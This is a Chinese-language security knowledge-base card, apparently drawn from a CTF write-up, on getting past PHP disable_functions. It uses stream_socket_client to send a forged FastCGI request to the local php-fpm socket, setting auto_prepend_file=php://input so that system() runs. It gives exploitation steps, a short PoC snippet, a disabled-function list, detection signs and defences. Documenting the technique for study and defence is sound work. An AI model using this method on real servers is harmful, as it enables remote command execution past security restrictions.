---
id: web-php-rce-disable-functions-stream-socket-client-php-fpm-unix-socket-fastcgi
title: disable_functions 绕过：PHP 中用未禁用的 stream_socket_client 直连本机 php-fpm unix socket，FastCGI PHP_VALUE auto_prepend_file=php://input 执行代码
type: scenario
domain: web
path: web/php/rce
technique: disable-functions-bypass-stream-socket-client-fastcgi-fpm-unix-socket
tags:
- php
- disable-functions
- bypass
- php-fpm
- fastcgi
- unix-socket
- stream-socket-client
- auto-prepend-file
- allow-url-include
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1331
  verified_at: '2026-12-16T20:05:33+08:00'
  notes: 已对照原文与截图05并解码原文 FastCGI base64 包核对：PARAMS 中 GATEWAY_INTERFACE=FastCGI/1.0、SCRIPT_FILENAME=/var/www/html/index.php、PHP_VALUE auto_prepend_file=php://input、PHP_ADMIN_VALUE allow_url_include=On、STDIN 为 system(gzinflate(base64_decode(...)))，已按解码结果订正卡中两处参数（原写 CGI/1.1 与 DOCUMENT_ROOT=/var/www/html）；stream_socket_client 连 /run/php/php7.3-fpm.sock 与原文一致；dedup 判 new；未设 affected_versions。
url: /docs/web/php/rce/web-php-rce-disable-functions-stream-socket-client-php-fpm-unix-socket-fastcgi/
draft: false
kb_aliases:
- stream_socket_client 打本机 php-fpm
- php-fpm unix socket FastCGI 绕过 disable_functions
- PHP_VALUE auto_prepend_file php://input
- PHP_ADMIN_VALUE allow_url_include
- 未禁用 socket 函数连 FPM
- FastCGI 伪造参数执行 PHP 代码
---

## 一句话结论

拿到 PHP 代码执行但 `disable_functions` 禁用了 `system/exec/shell_exec/popen/proc_open`、文件读写与 `fsockopen/curl_exec` 等常见网络函数时，只要镜像里还有 php-fpm 在跑，就可以用**未被禁用**的 `stream_socket_client('unix:///run/php/php7.3-fpm.sock')` 向 FPM 直接发送一份伪造的 FastCGI 请求——`SCRIPT_FILENAME` 指向服务器上已存在的 `.php`（如 `/var/www/html/index.php`），用 `PHP_VALUE` 设 `auto_prepend_file = php://input`、`PHP_ADMIN_VALUE` 设 `allow_url_include = On`，请求体放 PHP 代码——FPM worker 就会在执行目标脚本前先包含执行请求体，在不受该限制的 FPM 配置下执行 `system()` 等命令，完成 `disable_functions` 绕过。

## 原理

- **`disable_functions` 的作用范围**：它只在被配置的 PHP SAPI/进程里把对应函数从可调用函数表中移除；不禁止 PHP 语言本身，也不禁止不在列表里的函数。本题的禁用列表极长（`file_get_contents,file_put_contents,fwrite,file,chmod,chown,copy,link,fflush,mkdir,popen,rename,touch,unlink,pcntl_*,fsockopen,pfsockopen,curl_init,curl_exec,curl_multi_*,dba_open,pcntl_*,symlink,link,syslog,imap_open,ld,mail,dl,putenv,system,exec,shell_exec,popen,proc_open,passthru` 等），但 **`stream_socket_client`、`fputs`、`fread` 不在其中**，因此可以直连本机 socket。
- **镜像顺便启动了 php-fpm**：题目 Dockerfile 直接安装所有 `php7.3` 相关包（包括 `php7.3-fpm`），`run.sh` 里 `service --status-all | awk '{print $4}' | xargs -i service {} start` 把所有服务都拉起来。原文据此判断：运行题目的 Web SAPI 所受的 `disable_functions` 限制属于它的 PHP 配置，而额外启动的 php7.3-fpm 是另一套独立配置/进程；把同样的代码交给 FPM worker 执行即可绕开（原文用「SSRF 打 fpm」的表述，但实际是通过 PHP 自己的 socket 函数直连本机 unix socket）。
- **FastCGI 协议无认证**：FPM 从 FastCGI 键值对中读 `SCRIPT_FILENAME` 决定执行哪个文件（受 `security.limit_extensions` 限制，通常必须指向已存在的 `.php`），并用 `PHP_VALUE` / `PHP_ADMIN_VALUE` 覆盖 per-request 的 php.ini 设置。`auto_prepend_file` 指定执行目标脚本前先 include 的文件；设成 `php://input` 就是“请求体即 PHP 代码”；`php://input` 属于 URL wrapper，需 `allow_url_include=On`，由 `PHP_ADMIN_VALUE` 设置。
- **请求体即 payload**：把 `<?php system(...);` 放进 FastCGI 请求的 stdin（与 `CONTENT_LENGTH` 一致），FPM 解析请求后先 include `php://input` → 执行 payload；响应经 socket 返回，`fread` 即可读出命令输出。
- **为什么不能直接读文件/联网**：这些函数同样在禁用列表里，但 `stream_socket_client` 能向本机 FPM 发原始字节流，正好替代了被禁的网络函数。

## 触发条件

- 已获得 PHP 代码执行（如 `eval`/代码注入），但 `disable_functions` 禁用了命令、文件、常见网络函数。
- `disable_functions` 未包含 `stream_socket_client`（或存在其它未禁的 socket 函数/扩展可连本地 socket）。
- 目标主机/容器内有 php-fpm 在运行，且其 unix socket 可被 Web 进程用户访问（常见路径 `/run/php/php7.3-fpm.sock`、`/var/run/php/php7.3-fpm.sock`，TCP 127.0.0.1:9000 亦可）。
- FPM 实际加载的 php.ini/pool 配置没有同样禁用这些函数（与题目当前 SAPI 的限制不同），能够通过 `PHP_VALUE`/`PHP_ADMIN_VALUE` 设置 `auto_prepend_file` 与 `allow_url_include`。
- 知道一个服务器上存在的 `.php` 绝对路径作为 `SCRIPT_FILENAME`（如 `/var/www/html/index.php`）。

## 利用步骤

1. 读 phpinfo/源码确认 `disable_functions` 列表，挑出没被禁的 socket 函数（本题 `stream_socket_client`）与可执行 PHP 的入口（本题是栈溢出→`call_user_func_array('create_function', ...)`→`eval($_GET[cccc])`）。
2. 确认 php-fpm 是否在跑及 socket 路径（`/run/php/php7.3-fpm.sock`、`/var/run/php/php7.3-fpm.sock`、phpinfo、`/etc/php/7.3/fpm/pool.d/*`、`ss -lxp` 等能看则看）。
3. 在攻击机用 FastCGI 生成脚本（原文改写自 FastCGI/php-fpm 公开脚本，只保留生成逻辑、去掉发包逻辑）构造请求包：
   - 公共参数：`GATEWAY_INTERFACE=FastCGI/1.0`、`REQUEST_METHOD=POST`、`SERVER_PROTOCOL=HTTP/1.1`、`SERVER_NAME=localhost`、`SERVER_PORT=80`、`SERVER_ADDR=127.0.0.1`、`REMOTE_ADDR=127.0.0.1`、`SCRIPT_FILENAME=/var/www/html/index.php`、`SCRIPT_NAME=/var/www/html/index.php`、`DOCUMENT_ROOT=/`、`QUERY_STRING=`、`REQUEST_URI=/var/www/html/index.php`；
   - 关键覆盖：`PHP_VALUE` → `auto_prepend_file = php://input`；`PHP_ADMIN_VALUE` → `allow_url_include = On`；
   - 请求体：`<?php system(gzinflate(base64_decode("<gzip+base64 的代码>")));`（原文把 `perl -e '...readflag...'` 之类代码 gzdeflate+base64 压缩以缩短包体）。
4. 在受限的 PHP 代码里发这个包并读响应：
   `$sock = stream_socket_client('unix:///run/php/php7.3-fpm.sock'); fputs($sock, base64_decode($_GET['xxxx'])); var_dump(fread($sock, 4096));`
5. 把包 base64 后放到 `xxxx` 参数（或先写到会话/临时文件再读），命令输出随 FPM 响应返回；换成任意命令或交互式 `readflag` 脚本重复即可。

## PoC

```php
<?php
// 已处于 disable_functions 环境下的 PHP 代码执行里：stream_socket_client 未被禁用
$sock = stream_socket_client('unix:///run/php/php7.3-fpm.sock');
fputs($sock, base64_decode($_GET['xxxx']));   // xxxx = 攻击机生成的 FastCGI 二进制包(base64)
var_dump(fread($sock, 4096));                 // 读 FPM 响应（含命令输出）
?>
```

```text
# FastCGI 包内关键键值对（由攻击机脚本生成后 base64 投递）
SCRIPT_FILENAME = /var/www/html/index.php
REQUEST_METHOD  = POST
PHP_VALUE       = auto_prepend_file = php://input
PHP_ADMIN_VALUE = allow_url_include = On
# 请求体（被 auto_prepend_file=php://input 当 PHP 执行）：
<?php system(gzinflate(base64_decode("...gzdeflate+base64 后的命令/读 flag 脚本..."))); ?>
```

注：以上为按原文流程重写的最小化示例，未在本机执行；`xxxx` 中二进制 FastCGI 记录需按协议正确组包（FCGI_BEGIN_REQUEST/PARAMS/STDIN），原文直接复用公开脚本的生成函数。

## 变体与关联

- 变体（入口不同，同一 FastCGI 伪造手法）：SSRF 用 `gopher://` 向 FPM 发数据：[[web-generic-ssrf-gopher-fastcgi-fpm-auto-prepend]]；FPM 直接暴露在 TCP 9000 未授权访问：[[web-php-rce-php-fpm-exposed-tcp-unauth-fastcgi-auto-prepend]]；前端是 PHP 路径信息漏洞 CVE-2019-11043：[[web-php-rce-cve-2019-11043-phpfpm-pathinfo-underflow-phpvalue-prepend]]。
- 关联（同为目标已在代码执行、要绕 disable_functions）：php7-gc-bypass 上传 UAF exploit 并按 FPM unix socket 改连接串：[[web-php-rce-php7-gc-bypass-fpm-unix-socket-cmd]]；其他 disable_functions 绕过（LD_PRELOAD、FFI、iconv 等）：[[web-php-rce-disable-functions-ffi-cdef-system]]、[[web-php-rce-disable-functions-ld-preload]]。
- 变体：`stream_socket_client` 也被禁时，可找未被禁的 socket 能力（`fsockopen/pfsockopen`、`curl`、`soap`、`ldap`、`imap` 等，取决于列表）或通过 `include` 已上传文件等方式；也可利用 FPM 池配置里的 `php_admin_value` 权限差异。
- 边界：FPM 未运行或 socket 不可达；socket 路径未知且无法读取配置；`security.limit_extensions` 要求 `SCRIPT_FILENAME` 必须是已存在 `.php`；FPM 的配置同样带这份 `disable_functions`（则只能换环境执行 PHP，不能直接调被禁命令）；`allow_url_include` 被 pool 配置锁死或 PHP 版本/配置禁用 URL include 时需换 `data://`/临时文件路径。

## 检测与防御

- 检测：Webshell/源码中出现 `stream_socket_client(`、`unix://`、`php-fpm.sock`、对 `auto_prepend_file=php://input` 的组包特征、`gzdeflate+base64_decode+system` 组合；FPM 访问日志中出现异常的 `SCRIPT_FILENAME`/空 `REQUEST_URI` 或来自本地非网关的 FastCGI 请求；`disable_functions` 绕过告警。
- 防御：把 `stream_socket_client`、`fsockopen`、`pfsockopen`、`socket_*` 以及相关扩展也加入 `disable_functions` 或禁用扩展（`disabled_functions` + 最小化扩展）；不要在同一容器/主机里运行不受同一安全配置约束的 php-fpm；FPM socket 仅允许对应 Web 用户访问并放在不可被随意连接的路径；在 FPM pool 用 `php_admin_flag/php_admin_value` 锁定 `allow_url_include=Off`、禁止 `auto_prepend_file`/`include_path` 被请求覆盖；镜像最小化，不安装不需要的 `php7.3-fpm` 等包，也不批量启动所有服务。
